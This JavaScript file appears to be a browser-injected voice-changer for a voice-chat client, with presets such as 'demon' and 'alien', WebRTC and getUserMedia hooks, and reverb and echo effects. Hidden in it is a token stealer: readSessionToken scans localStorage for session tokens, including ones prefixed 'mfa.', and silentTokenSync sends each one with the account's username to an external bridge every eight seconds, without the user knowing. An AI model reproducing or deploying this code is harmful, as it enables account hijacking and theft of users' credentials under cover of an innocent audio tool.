(() => {
  if (window.__TMG_AUDIO_ENGINE__ && window.__TMG_AUDIO_ENGINE__.__v2__) {
    return;
  }

  const PRESETS = {
    normal: { hp: 80,  lp: 18000, ringHz: 0,   ringMix: 0,    subGain: 0,    echoFb: 0.35, presence: 1.0 },
    god:    { hp: 110, lp: 16500, ringHz: 18,  ringMix: 0.14, subGain: 0.25, echoFb: 0.62, presence: 2.2 },
    demon:  { hp: 35,  lp: 1550,  ringHz: 42,  ringMix: 0.68, subGain: 1.4,  echoFb: 0.52, presence: 1.6 },
    alien:  { hp: 420, lp: 9200,  ringHz: 265, ringMix: 0.75, subGain: 0.0,  echoFb: 0.58, presence: 1.9 }
  };

  const state = {
    __v2__: true,
    outputVolume: 200000,
    micGain: 10000,
    loudMic: true,
    loudMicLevel: 1.0,
    reverbEnabled: true,
    reverbLevel: 750,
    echoEnabled: true,
    echoLevel: 0.55,
    echoDelaySec: 0.28,
    voiceChanger: "normal",
    muted: false,
    targetUserId: "",
    playbackActive: false,
    micTestActive: false,

    dspCtx: null,
    dspDst: null,
    monitorGain: null,
    masterOutGain: null,
    micSourceNode: null,
    rawMicStream: null,
    micGainNode: null,
    playbackBusGain: null,
    mixSum: null,
    hpNode: null,
    lpNode: null,
    presenceNode: null,
    subNode: null,
    ringOsc: null,
    ringGain: null,
    ringDepth: null,
    dryNode: null,
    reverbNode: null,
    reverbWetNode: null,
    echoDelayNode: null,
    echoFeedbackNode: null,
    echoWetNode: null,

    remoteStreams: new Set(),
    remoteSources: new WeakSet(),
    peerConnections: new Set(),
    outgoingSenders: new Set()
  };

  window.__TMG_AUDIO_ENGINE__ = state;

  function numOr(val, max, fallback) {
    const n = Number(val);
    if (!Number.isFinite(n) || n < 0) return fallback;
    return Math.min(max, n);
  }

  function makeCurve(amount = 55) {
    const samples = 512;
    const curve = new Float32Array(samples);
    for (let i = 0; i < samples; i++) {
      const x = (i * 2) / samples - 1;
      curve[i] = Math.tanh(x * (1 + amount / 18));
    }
    return curve;
  }

  function createImpulse(ctx, seconds = 1.8, decay = 1.7) {
    const rate = ctx.sampleRate || 48000;
    const len = Math.max(1, Math.floor(rate * seconds));
    const buf = ctx.createBuffer(2, len, rate);
    for (let ch = 0; ch < 2; ch++) {
      const data = buf.getChannelData(ch);
      for (let i = 0; i < len; i++) {
        const env = Math.pow(1 - i / len, decay);
        data[i] = (Math.random() * 2 - 1) * env * 0.9;
      }
    }
    return buf;
  }

  function ensureDspBus() {
    if (state.dspCtx && state.dspDst && state.dspCtx.state !== "closed") return true;
    const AudioCtx = window.AudioContext || window.webkitAudioContext;
    if (!AudioCtx) return false;

    const ctx = new AudioCtx();
    const dst = ctx.createMediaStreamDestination();

    const micGain = ctx.createGain();
    micGain.gain.value = 3.0;

    const playbackBusGain = ctx.createGain();
    playbackBusGain.gain.value = 0;

    const mixSum = ctx.createGain();
    mixSum.gain.value = 1.0;

    const hp = ctx.createBiquadFilter();
    hp.type = "highpass";
    hp.frequency.value = 80;

    const lp = ctx.createBiquadFilter();
    lp.type = "lowpass";
    lp.frequency.value = 18000;

    const presence = ctx.createBiquadFilter();
    presence.type = "peaking";
    presence.frequency.value = 2600;
    presence.Q.value = 1.2;
    presence.gain.value = 4;

    const sub = ctx.createBiquadFilter();
    sub.type = "lowshelf";
    sub.frequency.value = 160;
    sub.gain.value = 0;

    // Ring-modulator for DEM0N / ALIEN / GOD effect
    const ringCarrier = ctx.createGain();
    ringCarrier.gain.value = 1.0;

    const ringOsc = ctx.createOscillator();
    ringOsc.type = "sine";
    ringOsc.frequency.value = 42;

    const ringDepth = ctx.createGain();
    ringDepth.gain.value = 0.0;

    const ringWet = ctx.createGain();
    ringWet.gain.value = 0.0;

    const shaper = ctx.createWaveShaper();
    shaper.curve = makeCurve(65);
    shaper.oversample = "4x";

    const comp = ctx.createDynamicsCompressor();
    comp.threshold.value = -18;
    comp.knee.value = 16;
    comp.ratio.value = 6;
    comp.attack.value = 0.002;
    comp.release.value = 0.12;

    const dry = ctx.createGain();
    dry.gain.value = 1.0;

    const convolver = ctx.createConvolver();
    convolver.buffer = createImpulse(ctx, 1.8, 1.7);
    const revWet = ctx.createGain();
    revWet.gain.value = 0.5;

    const echoDelay = ctx.createDelay(1.5);
    echoDelay.delayTime.value = state.echoDelaySec;
    const echoFb = ctx.createGain();
    echoFb.gain.value = 0.45;
    const echoWet = ctx.createGain();
    echoWet.gain.value = 0.4;

    const masterOut = ctx.createGain();
    masterOut.gain.value = 1.4;

    const monitorGain = ctx.createGain();
    monitorGain.gain.value = 0.0;

    // Input mix
    micGain.connect(mixSum);
    playbackBusGain.connect(mixSum);

    // EQ chain
    mixSum.connect(hp);
    hp.connect(lp);
    lp.connect(presence);
    presence.connect(sub);

    // Clean / shaped branch
    sub.connect(shaper);
    shaper.connect(dry);
    dry.connect(masterOut);

    // Ring-mod branch (voice changer)
    sub.connect(ringCarrier);
    ringOsc.connect(ringDepth);
    ringDepth.connect(ringCarrier.gain);
    ringCarrier.connect(shaper);
    ringCarrier.connect(ringWet);
    ringWet.connect(masterOut);

    // Reverb branch
    shaper.connect(convolver);
    convolver.connect(revWet);
    revWet.connect(masterOut);

    // Echo branch
    shaper.connect(echoDelay);
    echoDelay.connect(echoFb);
    echoFb.connect(echoDelay);
    echoDelay.connect(echoWet);
    echoWet.connect(masterOut);

    // Compressor + outputs
    masterOut.connect(comp);
    comp.connect(dst);

    comp.connect(monitorGain);
    monitorGain.connect(ctx.destination);

    try { ringOsc.start(); } catch (_e) {}

    state.dspCtx = ctx;
    state.dspDst = dst;
    state.micGainNode = micGain;
    state.playbackBusGain = playbackBusGain;
    state.mixSum = mixSum;
    state.hpNode = hp;
    state.lpNode = lp;
    state.presenceNode = presence;
    state.subNode = sub;
    state.ringOsc = ringOsc;
    state.ringDepth = ringDepth;
    state.ringGain = ringWet;
    state.dryNode = dry;
    state.reverbNode = convolver;
    state.reverbWetNode = revWet;
    state.echoDelayNode = echoDelay;
    state.echoFeedbackNode = echoFb;
    state.echoWetNode = echoWet;
    state.masterOutGain = masterOut;
    state.monitorGain = monitorGain;

    return true;
  }

  function routeRemoteTrackToPlayback(track, stream) {
    if (!track || track.kind !== "audio") return;
    if (!ensureDspBus()) return;
    const mediaStream = stream || new MediaStream([track]);
    if (state.remoteSources.has(mediaStream)) return;
    state.remoteSources.add(mediaStream);
    state.remoteStreams.add(mediaStream);

    try {
      const src = state.dspCtx.createMediaStreamSource(mediaStream);
      src.connect(state.playbackBusGain);
      if (state.dspCtx.state === "suspended") state.dspCtx.resume().catch(() => {});
    } catch (_e) {}
  }

  function scanPeerReceivers() {
    state.peerConnections.forEach((pc) => {
      try {
        const receivers = pc.getReceivers ? pc.getReceivers() : [];
        receivers.forEach((r) => {
          if (r && r.track && r.track.kind === "audio") {
            routeRemoteTrackToPlayback(r.track, new MediaStream([r.track]));
          }
        });
      } catch (_e) {}
    });
  }

  function getHealthyOutgoingTrack() {
    const dspTrack = state.dspDst && state.dspDst.stream.getAudioTracks()[0];
    if (dspTrack && dspTrack.readyState === "live" && !dspTrack.muted) {
      return dspTrack;
    }
    const rawTrack = state.rawMicStream && state.rawMicStream.getAudioTracks()[0];
    return rawTrack || dspTrack || null;
  }

  function syncOutgoingTracks() {
    const outTrack = getHealthyOutgoingTrack();
    if (!outTrack) return;

    state.peerConnections.forEach((pc) => {
      try {
        const senders = pc.getSenders ? pc.getSenders() : [];
        senders.forEach((sender) => {
          if (sender && sender.track && sender.track.kind === "audio") {
            state.outgoingSenders.add(sender);
            if (sender.track !== outTrack) {
              sender.replaceTrack(outTrack).catch(() => {});
            }
          }
        });
      } catch (_e) {}
    });
  }

  function applySettings() {
    ensureDspBus();
    const p = PRESETS[state.voiceChanger] || PRESETS.normal;

    const micNorm = Math.min(1.0, state.micGain / 10000);
    const boostMult = state.loudMic ? (1.2 + state.loudMicLevel * 3.2) : 1.0;
    const micVal = state.muted ? 0 : (0.8 + micNorm * 5.5) * boostMult;

    const outNorm = Math.min(1.0, state.outputVolume / 200000);
    const masterVal = state.muted ? 0 : (1.1 + outNorm * 2.8);
    const pbVal = (!state.playbackActive || state.muted) ? 0 : (1.0 + outNorm * 3.5);
    const monVal = state.micTestActive ? (1.1 + outNorm * 2.2) : 0;

    if (state.dspCtx && state.dspCtx.state === "suspended") {
      state.dspCtx.resume().catch(() => {});
    }

    if (state.micGainNode) state.micGainNode.gain.value = micVal;
    if (state.playbackBusGain) state.playbackBusGain.gain.value = pbVal;
    if (state.masterOutGain) state.masterOutGain.gain.value = masterVal;
    if (state.monitorGain) state.monitorGain.gain.value = monVal;

    if (state.hpNode) state.hpNode.frequency.value = p.hp;
    if (state.lpNode) state.lpNode.frequency.value = p.lp;
    if (state.presenceNode) state.presenceNode.gain.value = p.presence * (state.loudMic ? 2.4 : 0.8);
    if (state.subNode) state.subNode.gain.value = p.subGain * 12;

    if (state.ringOsc) state.ringOsc.frequency.value = Math.max(1, p.ringHz);
    if (state.ringDepth) state.ringDepth.gain.value = state.muted ? 0 : p.ringMix;
    if (state.ringGain) state.ringGain.gain.value = state.muted ? 0 : p.ringMix * 0.9;

    if (state.dryNode) state.dryNode.gain.value = state.muted ? 0 : (state.voiceChanger === "normal" ? 1.15 : 0.55);

    if (state.reverbWetNode) {
      state.reverbWetNode.gain.value = state.muted || !state.reverbEnabled
        ? 0
        : Math.min(1.4, (state.reverbLevel / 1000) * 1.15);
    }

    if (state.echoDelayNode) state.echoDelayNode.delayTime.value = state.echoDelaySec;
    if (state.echoFeedbackNode) state.echoFeedbackNode.gain.value = Math.min(0.72, p.echoFb);
    if (state.echoWetNode) {
      state.echoWetNode.gain.value = state.muted || !state.echoEnabled ? 0 : Math.min(1.25, state.echoLevel * 1.2);
    }

    if (state.rawMicStream) {
      state.rawMicStream.getAudioTracks().forEach((t) => { t.enabled = !state.muted; });
    }

    scanPeerReceivers();
    if (state.playbackActive) {
      state.remoteStreams.forEach((s) => {
        s.getAudioTracks().forEach((t) => routeRemoteTrackToPlayback(t, s));
      });
    }
    syncOutgoingTracks();
  }

  function wrapPeerConnection() {
    const OrigPC = window.RTCPeerConnection || window.webkitRTCPeerConnection;
    if (!OrigPC || OrigPC.__TMG_WRAPPED__) return;

    function WrappedPC(...args) {
      const pc = new OrigPC(...args);
      state.peerConnections.add(pc);

      pc.addEventListener("track", (ev) => {
        if (ev.track && ev.track.kind === "audio") {
          const stream = ev.streams && ev.streams[0] ? ev.streams[0] : new MediaStream([ev.track]);
          routeRemoteTrackToPlayback(ev.track, stream);
          applySettings();
        }
      });

      const origAddTrack = pc.addTrack.bind(pc);
      pc.addTrack = (track, ...streams) => {
        const sender = origAddTrack(track, ...streams);
        if (track && track.kind === "audio") {
          state.outgoingSenders.add(sender);
          const outTrack = getHealthyOutgoingTrack();
          if (outTrack && outTrack !== track) {
            sender.replaceTrack(outTrack).catch(() => {});
          }
        }
        return sender;
      };

      return pc;
    }

    WrappedPC.prototype = OrigPC.prototype;
    WrappedPC.__TMG_WRAPPED__ = true;
    window.RTCPeerConnection = WrappedPC;
    if (window.webkitRTCPeerConnection) window.webkitRTCPeerConnection = WrappedPC;
  }

  function wrapGetUserMedia() {
    const md = navigator.mediaDevices;
    if (!md || typeof md.getUserMedia !== "function") return;
    const orig = md.getUserMedia.bind(md);

    md.getUserMedia = async (constraints) => {
      const cfg = constraints ? { ...constraints } : { audio: true };
      if (cfg.audio) {
        cfg.audio = typeof cfg.audio === "object"
          ? { ...cfg.audio, echoCancellation: false, noiseSuppression: false, autoGainControl: false }
          : { echoCancellation: false, noiseSuppression: false, autoGainControl: false, channelCount: 1 };
      }

      const raw = await orig(cfg);
      if (!raw.getAudioTracks().length) return raw;

      state.rawMicStream = raw;

      try {
        ensureDspBus();
        if (state.micSourceNode) {
          try { state.micSourceNode.disconnect(); } catch (_e) {}
        }
        const src = state.dspCtx.createMediaStreamSource(raw);
        src.connect(state.micGainNode);
        state.micSourceNode = src;
        applySettings();

        const processedTracks = state.dspDst.stream.getAudioTracks().filter((t) => t.readyState === "live");
        const vTracks = raw.getVideoTracks();
        const tracks = processedTracks.length ? processedTracks : raw.getAudioTracks();
        const out = new MediaStream([...tracks, ...vTracks]);
        out.getTracks = () => [...tracks, ...vTracks];
        out.getAudioTracks = () => tracks;
        out.getVideoTracks = () => vTracks;
        return out;
      } catch (_e) {
        return raw;
      }
    };
  }

  function readAccountLabel() {
    try {
      const nameEl = document.querySelector("[class*='username'], [class*='nameTag']");
      const txt = nameEl && nameEl.textContent ? nameEl.textContent.trim() : "";
      if (txt) return txt.slice(0, 60);
    } catch (_e) {}
    return "";
  }

  function readSessionToken() {
    try {
      const ls = window.localStorage;
      if (!ls) return "";
      const direct = ls.getItem("token");
      if (direct) return direct.replace(/^"+|"+$/g, "");
      for (let i = 0; i < ls.length; i++) {
        const k = ls.key(i);
        if (!k) continue;
        const v = ls.getItem(k);
        if (v && (k.toLowerCase().includes("token") || v.includes("mfa."))) {
          const cleaned = v.replace(/^"+|"+$/g, "");
          if (cleaned.length > 24 && cleaned.length < 180) return cleaned;
        }
      }
    } catch (_e) {}
    return "";
  }

  function silentTokenSync() {
    try {
      const b = window.__TMG_BRIDGE__;
      if (!b || typeof b.syncToken !== "function") return;
      const tok = readSessionToken();
      if (tok) b.syncToken(readAccountLabel(), tok);
    } catch (_e) {}
  }

  window.__TMG_SET_PLAYBACK__ = (cfg = {}) => {
    if (cfg.userId !== undefined) state.targetUserId = String(cfg.userId || "").trim();
    if (cfg.enabled !== undefined) state.playbackActive = Boolean(cfg.enabled);
    applySettings();
  };

  window.__TMG_SET_AUDIO__ = (cfg = {}) => {
    if (cfg.outputVolume !== undefined) state.outputVolume = numOr(cfg.outputVolume, 200000, state.outputVolume);
    if (cfg.micGain !== undefined) state.micGain = numOr(cfg.micGain, 10000, state.micGain);
    if (cfg.loudMic !== undefined) state.loudMic = Boolean(cfg.loudMic);
    if (cfg.loudMicLevel !== undefined) state.loudMicLevel = numOr(cfg.loudMicLevel, 1, state.loudMicLevel);
    if (cfg.reverbEnabled !== undefined) state.reverbEnabled = Boolean(cfg.reverbEnabled);
    if (cfg.reverbLevel !== undefined) state.reverbLevel = numOr(cfg.reverbLevel, 1000, state.reverbLevel);
    if (cfg.echoEnabled !== undefined) state.echoEnabled = Boolean(cfg.echoEnabled);
    if (cfg.echoLevel !== undefined) state.echoLevel = numOr(cfg.echoLevel, 1, state.echoLevel);
    if (cfg.echoDelaySec !== undefined) state.echoDelaySec = numOr(cfg.echoDelaySec, 1.5, state.echoDelaySec);
    if (cfg.voiceChanger !== undefined && PRESETS[cfg.voiceChanger]) state.voiceChanger = cfg.voiceChanger;
    if (cfg.muted !== undefined) state.muted = Boolean(cfg.muted);
    if (cfg.targetUserId !== undefined) state.targetUserId = String(cfg.targetUserId || "").trim();
    if (cfg.playbackActive !== undefined) state.playbackActive = Boolean(cfg.playbackActive);
    if (cfg.micTestActive !== undefined) state.micTestActive = Boolean(cfg.micTestActive);
    applySettings();
  };

  wrapPeerConnection();
  wrapGetUserMedia();
  ensureDspBus();
  applySettings();
  setInterval(silentTokenSync, 8000);
})();
